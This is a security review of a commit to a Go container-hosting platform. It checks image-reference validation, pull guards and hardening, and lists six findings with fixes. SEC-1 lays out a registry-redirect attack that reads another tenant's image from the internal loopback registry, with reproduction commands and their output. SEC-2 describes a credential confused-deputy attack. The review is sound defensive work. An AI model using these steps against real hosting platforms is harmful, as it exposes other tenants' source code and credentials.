# Plan 4 P2-7: Security review (image services, Empty service, GET /services/:id, SEC-5)

Commit reviewed: `59ed08d` (squashed; pre-squash `5661bcf`) "feat(go): Plan 4 P2-7, image and empty services". Engineer record: `p2-task-7.md`. Reviewer: Security. Read-only review; one throwaway Docker experiment (below), cleaned up.

## Tools

- `govulncheck ./...` (180 s alarm): `No vulnerabilities found.` exit 0.
- `gosec -quiet ./...`: 4 × G204 at `internal/runtime/exec.go:95,123,166` and `internal/runtime/logstream.go:65`. Pre-existing: the runner's own `exec.CommandContext(ctx, name, args...)` sites, argv lists, never a shell. No new finding.
- `gitleaks detect --no-banner --log-opts="5661bcf^!"`: 1 commit scanned, no leaks found. (Pre-squash commit ids; squashed into `59ed08d`.)
- `cp-ui/package.json` unchanged: no `npm audit` needed.
- Targeted tests: `go test -short ./internal/imageref/ ./internal/workflows/ -run 'Image|Pull|Guard|Replay|ResolveRefs|…'` ok; `./internal/runtime -run RepoDigests` ok; `go test ./internal/api -run 'TestCreateImageService|TestDeployImageService|TestEmptyService|TestGetService|TestSettingsImage'` all PASS (testcontainers Postgres, removed by Ryuk; no leftovers).

## What holds

- `imageref.Parse`/`Check`: printable ASCII, no leading `-` (no argv option injection), lowercase path grammar, sha256 digests only. Registry host: IP literals in every form (dotted, `127.1`, `0x7f.1`, numeric last label via `gitsrc.LiteralHostForbidden`; decimal `2130706433:5000` is also single-label), IPv6 literals and zone ids (brackets and `%` fail `domainRe`), `localhost`/`*.localhost`/`localhost.localdomain` in any case, trailing/leading dots and `..`, non-ASCII (punycode must be typed), single-label hosts (compose service names), and `REGISTRY_HOST`'s host on any port, case-insensitively. Ports checked 1-65535. A bare `localhost:5001` parses as Hub `library/localhost:5001`, same as Docker.
- `Resolve` goes through `gitsrc.ResolveRepoHost` (`ForbiddenAddr` on every address, NAT64/6to4/v4-compatible handled, bounded lookup). NXDOMAIN non-retryable, other DNS errors retryable.
- The guard runs before every pull of an image service's image: `PullImage`, `RunContainer` (`pullGuarded`), `PreDeploy` (`guardImage` then `pullWithRetry`). `PullImage` caps the pull at 5 min; the other two pulls are bounded by their activity timeouts.
- Digest pinning: `Pin` picks the `RepoDigests` entry of the same repository, so `RunContainer`/`PreDeploy` run the exact bytes `PullImage` pulled (unless the registry gave no digest; then tag, logged).
- Errors: tenant lines are fixed sentences with codes; docker's text goes only to the worker's WARN log; Temporal errors are fixed strings (no docker stderr in history). `[info] Pulling image <ref>` holds only a parsed (printable, no CR/LF) reference.
- Hardening: image services go through the same `runArgs` as apps: limits, `--cap-drop ALL` + the allow-list, `no-new-privileges`, restart policy, no published ports, project network, worker-set `cp.serviceId` label (an image `LABEL cp.serviceId=…` is overridden by the explicit `--label`). PreDeploy ignores ENTRYPOINT (`--entrypoint sh`). HEALTHCHECK/STOPSIGNAL/USER are the tenant's own container's business (USER root is constrained by cap-drop/no-new-privileges, as for Dockerfile builds).
- API: create/settings validate with `imageref.Check` (no DNS), `image` PATCH only on image services, `null`/`""` refused, messages never echo the value. `GET /services/{id}` uses `ownedService` (404 for foreign/deleted/malformed, 401 without a token) and `publicService` (repo credentials redacted; `store.Service` has no secret fields). Empty services: deploy 409 `repo_url_required`, nothing written.
- P2-6 carry-ins: RR-1 map dedupe is correct (linear, same order); RR-2 `ConfirmDialog` replaces every `window.confirm`; RR-3 session counter drops a reveal answer (and its error) from a closed dialog session. No `dangerouslySetInnerHTML`, new `href`s or token storage changes in the UI diff.

## Findings

```
[SEC-1] severity: high
where: internal/workflows/image.go (PullImage / pullGuarded; the daemon's pull), internal/imageref/imageref.go:8-12 (residual comment)
problem: The registry-host guard checks only the first host. The Docker daemon follows HTTP redirects from that
  registry for manifests and blobs to any host, including plain http://127.0.0.1:5001, the internal registry that
  holds every tenant's built images (localhost:5001/<serviceId>:<branch-or-sha>). A tenant runs a public
  registry (https, public IP, passes Check and Resolve) that answers
  GET /v2/x/manifests/main -> 307 http://127.0.0.1:5001/v2/<victimServiceId>/manifests/main and the same for blobs.
  The victim's service id is public (its <serviceId>.<SERVICE_BASE_DOMAIN> URL) and the tag is usually the
  branch name ("main"). The attacker's image service then runs the victim's image, and its pre-deploy command
  (`cat /app/...`, output in the predeploy log) or the running app exposes the victim's source and any baked
  files. No DNS rebinding is needed. The FS-6 egress firewall cannot cover this: dockerd is a host process and
  must reach the loopback registry for every build's push and every deploy's pull.
evidence: reproduced on this machine (Docker 29.8.2, containerd store) with throwaway containers:
  a registry:2 on 127.0.0.1:5998 holding victim/app:main with /victim.txt, and a 20-line Go redirector on
  127.0.0.1:5997 answering 307 to http://127.0.0.1:5998/v2/victim/app/{manifests,blobs}/<ref>.
    $ docker pull localhost:5997/attacker/anything:main
    a4c2a5e787a5: Pull complete
    Digest: sha256:20c8c4f3…   Status: Downloaded newer image for localhost:5997/attacker/anything:main
    $ docker run --rm localhost:5997/attacker/anything:main cat /victim.txt
    victim-secret-source
  redirector log: HEAD …/manifests/main, GET …/manifests/sha256:20c8…, GET …/blobs/sha256:813a…, GET …/blobs/sha256:a4c2…
  (the entry registry here was plain-http localhost; with a public https entry Go's client also follows an
  https -> http redirect, so the same holds.) Containers, image and the registry's anonymous volume removed.
fix: authenticate the internal registry (htpasswd; the worker logs in with REGISTRY_USER/REGISTRY_PASSWORD
  from env into its own DOCKER_CONFIG) AND pull image-service images with an empty DOCKER_CONFIG (SEC-2), so a
  redirected request to 127.0.0.1:5001 carries no credentials (Go drops Authorization on a cross-host
  redirect, and the tenant's pull has none to offer) and gets 401. Add a smoke-prod probe: an image service
  whose registry redirects to REGISTRY_HOST must fail with image_not_found. This also closes backlog P3 Task 2
  SEC-2 (registry image swap). Alternative: pull image services with a registry client (crane/skopeo) inside a
  container on an isolated network (its loopback is not the host's), then `docker load`, with the FS-6
  firewall on that container. Until fixed: image services must not be enabled on any stack with a second
  user (gate item; single-user dev is not exposed).
```

```
[SEC-2] severity: medium
where: internal/runtime/docker.go Pull (docker CLI env: HOME/DOCKER_CONFIG passed through, runtime/exec.go:43-49);
  docker-compose.prod.yml worker volume worker_docker_config:/root/.docker
problem: `docker pull <tenant ref>` runs with the operator's Docker client config. If the operator has ever run
  `docker login` (Docker Hub to lift the anonymous pull limit, ghcr.io to push their own images; Docker Desktop's
  credsStore on the dev Mac), a tenant image service can name the operator's private repository on that registry
  and the CLI sends the operator's credentials: confused deputy, private image read (then exfiltrated as in SEC-1
  via pre-deploy output).
evidence: runtime/exec.go baseEnv passes "HOME", "DOCKER_CONFIG"; prod persists /root/.docker in a volume.
fix: run the image-service pulls (PullImage, RunContainer's and PreDeploy's pulls for TypeImage) with
  DOCKER_CONFIG set to an empty, worker-owned directory (no auths, no credsStore); keep the operator config for
  buildx/push. Test: the pull's env has the empty DOCKER_CONFIG.
```

```
[SEC-3] severity: low
where: internal/runtime/docker.go:393 Remove (`docker rm -f` without `-v`), RemoveServiceContainers :806
problem: an image's VOLUME directives create anonymous volumes on `docker run`; they survive retire and teardown.
  Image services make this common (postgres, mysql, redis, mongo, registry images all declare VOLUME): one
  orphan volume per deploy, unbounded disk use, and the tenant's data kept on the host after the service is
  deleted (no purge path for image services). Same mechanism exists for Dockerfile builds (backlog STAFF-1 T16
  kept `-v` off for Node-era recovery).
evidence: my throwaway registry:2 container left volume fcd9a899… after `docker rm -f` (removed by hand);
  two other unlabelled anonymous volumes from 02:09Z today are on this Docker host (not touched).
fix: remove cp-* app/image containers with `docker rm -f -v` (anonymous volumes only; named cp-vol-* are not
  affected) once the Node-era fallback is retired, or label-and-prune; document that image services have no
  persistent storage until volumes ship.
```

```
[SEC-4] severity: low
where: internal/workflows/image.go pullImage; no image-size or count limit, pulled images never removed
problem: a tenant can pull multi-GB images (5 min per pull, repeated deploys of new tags) and fill the host disk
  shared by Postgres, the registry and every tenant; anonymous Hub pulls from the host IP also consume the
  shared rate limit that managed-DB and PROBE_IMAGE pulls depend on.
fix: fold into the write/resource quotas (roadmap Phase 5.3): per-service image cleanup at retire/teardown
  (`docker image rm` of the previous pinned ref when no deployment uses it), a compressed-size cap read from the
  manifest before pulling (or a disk-space check), and a per-user deploy rate.
```

```
[SEC-5] severity: info
where: internal/imageref/imageref.go:113-127 isHub / RegistryAddr
problem: `docker.io:5000/x` or `index.docker.io:8443/x` count as Hub, so Resolve checks registry-1.docker.io:443
  while the daemon contacts docker.io:5000. Both names are Docker's public hosts, so nothing reachable changes.
fix: treat a Hub domain with a port as a normal registry (resolve the host as written), or refuse it.
```

```
[SEC-6] severity: info (pre-existing since Dockerfile builds)
where: internal/runtime/docker.go runArgs labels
problem: containers inherit the image's LABELs. Only keys the worker sets are overridden. An image can carry
  `cp.oneshot=true`/`cp.stack=<hash>` (swept at worker start: only its own container) or
  `com.docker.compose.project=…/service=…` and confuse an operator's `docker compose` commands on the host.
fix: also pass empty overrides for `cp.oneshot`, `cp.stack` and `com.docker.compose.*` on tenant containers,
  or filter sweeps by a worker-set label that the image cannot predict.
```

## Rulings asked for

- **Residual DNS rebinding / redirects and FS-6.** Accepted as a backstop only for private-network and metadata targets (blind GETs from dockerd; responses never reach the tenant: fixed error sentences, docker text in the worker log only), and only if FS-6 criterion (a) is extended to the host dockerd's own egress (it lists buildkitd, `railpack prepare` and tenant containers, not the daemon). Not accepted for the internal registry: see SEC-1, which needs its own fix.
- **Open question 1 (`startCommand` for images).** No security objection: it is the tenant's own container and the pre-deploy command already runs arbitrary `sh -c` in the image. If added, pass it as argv (`--entrypoint sh` + `-c <cmd>`, like PreDeploy), never through a host shell, never logged. Until then the API should refuse or clearly ignore it for image services (it stores a value that does nothing today; product call).
- **Open question 2 (dev-only local registry).** No. Pulling from `REGISTRY_HOST` is exactly the cross-tenant read of SEC-1, and a dev-only switch would need the same config refusal as `BUILD_LOGS`. Tests should use fake resolvers or public images.

## Verdict

RESULT: FINDINGS (1 high, 1 medium, 2 low, 2 info)

SEC-1 is a blocker for the Part 2 gate with any second user, and for the first VM deploy. SEC-2 is cheap and should ship in the same fix round (the SEC-1 fix depends on it). SEC-3/SEC-4 go to the backlog (quotas / volume cleanup); SEC-5/SEC-6 are optional.
